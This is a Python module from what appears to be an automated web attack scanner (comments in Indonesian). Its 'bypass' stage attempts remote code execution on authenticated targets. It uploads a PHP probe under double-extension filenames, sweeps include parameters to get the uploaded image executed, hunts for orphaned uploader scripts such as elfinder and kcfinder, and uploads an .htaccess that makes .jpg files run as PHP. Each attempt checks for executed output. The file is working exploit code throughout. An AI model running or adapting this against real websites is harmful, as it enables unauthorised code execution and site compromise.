# stages/s9_bypass.py
import re
import random
import string
from urllib.parse import urljoin, urlparse
from core.stage import BaseStage
from core.context import ScanContext
from core.http import (
    record_status,
    polite_delay,
    is_wall_response,
    matches_baseline,
    MAX_REQUESTS_PER_STAGE,
)

PROBE = b"<?php echo 7*191; ?>"
DOUBLE_EXT = [".php.jpg", ".jpg.php", ".php.", ".pHp", ".php5.jpg", "..php"]
ORPHAN_HANDLERS = [
    "upload.php", "uploader.php", "up.php", "filemanager.php", "media.php",
    "import.php", "ajax_upload.php", "uploadify.php", "upload_image.php",
    "uploadfile.php", "image_upload.php", "elfinder/connector.php",
    "kcfinder/browse.php", "kcfinder/upload.php", "ckeditor/upload.php",
]
ORPHAN_FIELDS = ["files[]", "file", "upload", "image", "uploaded_file", "Filedata"]
INCLUDE_PARAMS = [
    "page", "file", "view", "include", "template", "path",
    "load", "doc", "f", "src", "content", "halaman"
]
HTACCESS_BODY = b"AddType application/x-httpd-php .jpg .jpeg .png\n"

STATIC_BAD = ("index", "config", "logout", "login", "header", "footer", "main.", "home.")


def _looks_uploader(text: str) -> bool:
    low = (text or "").lower()
    if 'type="file"' in low or "type='file'" in low:
        return True
    if '"uploads":' in low or "'uploads':" in low or '{"uploads"' in low or '"uploads"' in low:
        return True
    if '"files":' in low or "'files':" in low or '{"files"' in low:
        return True
    if 'name="filedata"' in low or "name='filedata'" in low:
        return True
    if "connector=" in low:
        return True
    return False


def _find_uploaded_url(ctx: ScanContext, res, filename: str, action_url: str = "", counter: dict = None):
    base = str(ctx.target.base_url).rstrip("/")
    tried_urls = {a.get("url") for a in ctx.attempts if a.get("url")}
    candidates = []
    stem = filename.rsplit(".", 1)[0].lower()
    token_hint = stem[-6:] if len(stem) >= 6 else stem

    # 1. Nama persis di response (dengan atau tanpa tanda kutip)
    for c in re.findall(r"""["']?([\w\-/\.%]*""" + re.escape(filename) + r""")["']?""", res.text or "", re.I):
        if c not in candidates:
            candidates.append(c)

    # 2. Kandidat file berekstensi umum di response — P10-3: WAJIB memuat
    # stempel probe (stem/token). Tanpa ini aset halaman (../img/logo.png)
    # dianggap "file tersimpan" -> stored_url palsu tiap percobaan.
    for c in re.findall(r"""["']?([\w\-/\.%]+\.(?:php\d?|phtml|phar|jpe?g|png|gif|inc))["']?""", res.text or "", re.I):
        low = c.lower()
        if any(bad in low for bad in STATIC_BAD):
            continue
        if stem not in low and token_hint not in low:
            continue
        if c not in candidates:
            candidates.append(c)

    # 3. Blind probing: action_dir, panel_dir, dir umum
    dirs = []
    if action_url:
        try:
            ap = urlparse(action_url)
            dirs.append("/".join(ap.path.split("/")[:-1]) + "/")
        except Exception:
            pass
    if ctx.panel_url:
        try:
            pp = urlparse(ctx.panel_url)
            dirs.append("/".join(pp.path.split("/")[:-1]) + "/")
        except Exception:
            pass
    dirs += ["/uploads/", "/uploads/gallery/", "/gallery/", "/files/", "/images/", "/media/", "/assets/", "/"]

    for d in dirs:
        cand = base + d + filename
        if cand not in candidates:
            candidates.append(cand)

    fetched = 0
    for cand in candidates[:20]:          # P10-3: cap kandidat
        u = cand if str(cand).startswith("http") else base + "/" + str(cand).lstrip("/")
        if u in tried_urls:
            continue
        fetched += 1
        if fetched > 15:                  # cap PER-PANGGILAN, bukan global
            break
        if counter is not None:           # P10-5: GET pencarian ikut budget
            counter["n"] = counter.get("n", 0) + 1
        try:
            vr = ctx.client.get(u)
            if vr.status_code == 200:
                return u
        except Exception:
            continue
    return None


class S9Bypass(BaseStage):
    @property
    def name(self) -> str:
        return "Tahap 9 - Bypass"

    def can_run(self, ctx: ScanContext) -> bool:
        if not getattr(ctx, "is_authenticated", False):
            return False
        if ctx.verdict in (
            "BLOCKED", "BLOCKED_WALL", "AUTH_FAILED",
            "RCE", "RCE_THEN_DELETED",
        ):
            return False
        return True

    def _check_exec(self, ctx: ScanContext, url: str) -> bool:
        try:
            vr = ctx.client.get(url)
            body = vr.text or ""
            return vr.status_code == 200 and "1337" in body and "<?php" not in body
        except Exception:
            return False

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Menjalankan ladder bypass...")

        base = str(ctx.target.base_url).rstrip("/")
        token = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        tried = []
        wall_count = 0
        req_count = 0
        bypass_info = ctx.phpinfo.setdefault("bypass", {})
        bypass_info.setdefault("tried", tried)
        bypass_info.setdefault("hits", [])
        bypass_info["tried"] = tried

        cap = MAX_REQUESTS_PER_STAGE.get(9, 70)
        find_counter = {"n": 0}    # P10-5: GET dari _find_uploaded_url ikut dihitung

        def budget_ok() -> bool:
            return (
                req_count + find_counter["n"] < cap
                and ctx.blocked_streak < 2
                and ctx.verdict not in ("BLOCKED", "BLOCKED_WALL")
            )

        form = ctx.active_form
        if not form and ctx.upload_forms:
            form = ctx.upload_forms[0]

        action_url = form["action_url"] if form else (ctx.target.upload_url or "")
        if action_url and action_url.startswith("/"):
            action_url = base + action_url

        field_name = form["file_fields"][0] if form else "file"
        data_fields = form.get("data_fields", {}) if form else {}
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}

        def note_wall(res) -> bool:
            nonlocal wall_count
            if is_wall_response(res):
                wall_count += 1
                ctx.phpinfo["js_wall"] = True
                return True
            wall_count = 0
            return False

        # B1: double-extension
        if action_url and budget_ok():
            for ext in DOUBLE_EXT:
                if not budget_ok():
                    break
                fname = f"up{token}{ext}"
                req_count += 1
                polite_delay(0.3, 0.8)
                try:
                    res = ctx.client.post(
                        action_url,
                        files={field_name: (fname, PROBE, "image/jpeg")},
                        data=data_fields,
                        headers=ajax_headers,
                    )
                    record_status(ctx, res.status_code)
                    if note_wall(res):
                        continue

                    stored_url = _find_uploaded_url(ctx, res, fname, action_url=action_url, counter=find_counter)
                    tried.append({
                        "vector": "B1", "filename": fname,
                        "status": res.status_code, "stored": stored_url,
                    })

                    if stored_url and self._check_exec(ctx, stored_url):
                        print(f"      [v] B1 RCE: {stored_url}")
                        ctx.verdict = "RCE"
                        ctx.attempts.append({
                            "kind": "probe", "filename": fname, "url": stored_url,
                            "marker": "1337", "status": res.status_code,
                            "vector": "B1 double-ext",
                        })
                        ctx.evidence.append(f"B1: {stored_url} -> 1337")
                        ctx.phpinfo["bypass"].setdefault("hits", []).append({
                            "label": "B1 double-ext",
                            "url": stored_url,
                            "filename": fname,
                        })
                        return
                except Exception as e:
                    print(f"      [!] B1 error {fname}: {e}")
                if wall_count >= 3:
                    ctx.verdict = "BLOCKED"
                    ctx.aborted = True
                    return

        # B2: image + include parameter
        if action_url and ctx.crawl_pages and budget_ok():
            fname = f"im{token}.jpg"
            req_count += 1
            polite_delay(0.3, 0.8)
            try:
                res = ctx.client.post(
                    action_url,
                    files={field_name: (fname, PROBE, "image/jpeg")},
                    data=data_fields,
                    headers=ajax_headers,
                )
                record_status(ctx, res.status_code)
                if not note_wall(res):
                    img_url = _find_uploaded_url(ctx, res, fname, action_url=action_url, counter=find_counter)
                    tried.append({
                        "vector": "B2", "filename": fname,
                        "status": res.status_code, "stored": img_url,
                    })
                    if img_url:
                        for page_url in ctx.crawl_pages[:6]:
                            for param in INCLUDE_PARAMS:
                                if not budget_ok():
                                    break
                                req_count += 1
                                polite_delay(0.2, 0.5)
                                sep = "&" if "?" in page_url else "?"
                                target_url = f"{page_url}{sep}{param}={img_url}"
                                if self._check_exec(ctx, target_url):
                                    print(f"      [v] B2 RCE: {target_url}")
                                    ctx.verdict = "RCE"
                                    ctx.attempts.append({
                                        "kind": "probe", "filename": fname,
                                        "url": target_url, "marker": "1337",
                                        "vector": "B2 include param",
                                    })
                                    ctx.evidence.append(f"B2: {target_url} -> 1337")
                                    ctx.phpinfo["bypass"].setdefault("hits", []).append({
                                        "label": "B2 include param",
                                        "url": target_url,
                                        "filename": fname,
                                    })
                                    return
            except Exception as e:
                print(f"      [!] B2 error: {e}")

        # B3: orphan handler sweep
        panel_dir = "/admin/"
        if ctx.panel_url:
            try:
                p = urlparse(ctx.panel_url)
                panel_dir = "/".join(p.path.split("/")[:-1]) + "/"
            except Exception:
                pass

        for handler in ORPHAN_HANDLERS:
            if wall_count >= 3 or not budget_ok():
                break
            seen_h = set()
            for d in (panel_dir, "/admin/", "/"):
                h_url = urljoin(base + "/", (d + handler).lstrip("/"))
                if h_url in seen_h:
                    continue
                seen_h.add(h_url)
                if not budget_ok():
                    break
                req_count += 1
                polite_delay(0.2, 0.5)
                try:
                    res = ctx.client.get(h_url)
                    record_status(ctx, res.status_code)
                    if note_wall(res):
                        break
                    if matches_baseline(res, ctx.phpinfo.get("baseline")):
                        continue
                    if res.status_code != 200:
                        continue
                    if not _looks_uploader(res.text):
                        continue

                    print(f"      [~] Handler uploader hidup: {h_url}")
                    for field in ORPHAN_FIELDS:
                        if not budget_ok():
                            break
                        req_count += 1
                        polite_delay(0.3, 0.8)
                        fname = f"orph{token}.php"
                        res2 = ctx.client.post(
                            h_url,
                            files={field: (fname, PROBE, "image/jpeg")},
                        )
                        record_status(ctx, res2.status_code)
                        if note_wall(res2):
                            break

                        stored_url = _find_uploaded_url(ctx, res2, fname, action_url=h_url, counter=find_counter)
                        tried.append({
                            "vector": "B3", "url": h_url, "field": field,
                            "status": res2.status_code, "stored": stored_url,
                        })

                        if stored_url and self._check_exec(ctx, stored_url):
                            print(f"      [v] B3 RCE: {stored_url}")
                            ctx.verdict = "RCE"
                            ctx.attempts.append({
                                "kind": "probe", "filename": fname, "url": stored_url,
                                "marker": "1337", "status": res2.status_code,
                                "vector": "B3 orphan handler",
                            })
                            ctx.evidence.append(f"B3: {stored_url} -> 1337")
                            ctx.phpinfo["bypass"].setdefault("hits", []).append({
                                "label": "B3 orphan handler",
                                "url": stored_url,
                                "filename": fname,
                                "handler": h_url,
                            })
                            return
                except Exception:
                    continue
                if wall_count >= 3:
                    break

        if wall_count >= 3:
            print("      [!] Terlalu banyak wall berturut-turut. Berhenti (BLOCKED).")
            ctx.verdict = "BLOCKED"
            ctx.aborted = True
            return

        # B4: .htaccess (opt-in)
        if getattr(ctx, "htaccess_mode", False) and action_url:
            req_count += 1
            try:
                res = ctx.client.post(
                    action_url,
                    files={field_name: (".htaccess", HTACCESS_BODY, "application/octet-stream")},
                    data=data_fields,
                    headers=ajax_headers,
                )
                record_status(ctx, res.status_code)
                tried.append({"vector": "B4", "status": res.status_code})
                ctx.evidence.append("B4 .htaccess dicoba — WAJIB hapus manual kalau tersimpan")
                # P10-4: B4 harus diverifikasi. v9 lama cuma POST .htaccess lalu
                # selesai -> mustahil jadi RCE. Upload probe .jpg lalu cek 1337.
                if not note_wall(res) and budget_ok():
                    fname = f"hx{token}.jpg"
                    req_count += 1
                    res2 = ctx.client.post(
                        action_url,
                        files={field_name: (fname, PROBE, "image/jpeg")},
                        data=data_fields,
                        headers=ajax_headers,
                    )
                    record_status(ctx, res2.status_code)
                    if not note_wall(res2):
                        stored_url = _find_uploaded_url(
                            ctx, res2, fname, action_url=action_url, counter=find_counter
                        )
                        tried.append({"vector": "B4", "filename": fname, "stored": stored_url})
                        if stored_url and self._check_exec(ctx, stored_url):
                            print(f"      [v] B4 RCE: {stored_url}")
                            ctx.verdict = "RCE"
                            ctx.attempts.append({
                                "kind": "probe", "filename": fname, "url": stored_url,
                                "marker": "1337", "status": res2.status_code,
                                "vector": "B4 htaccess AddType",
                            })
                            ctx.evidence.append(f"B4: {stored_url} -> 1337")
                            ctx.phpinfo["bypass"].setdefault("hits", []).append({
                                "label": "B4 .htaccess AddType",
                                "url": stored_url,
                                "filename": fname,
                            })
                            return
            except Exception:
                pass

        ctx.phpinfo["bypass"]["wall_count"] = wall_count
        print(f"      -> Bypass selesai tanpa RCE (dicoba {len(tried)} kandidat non-wall)")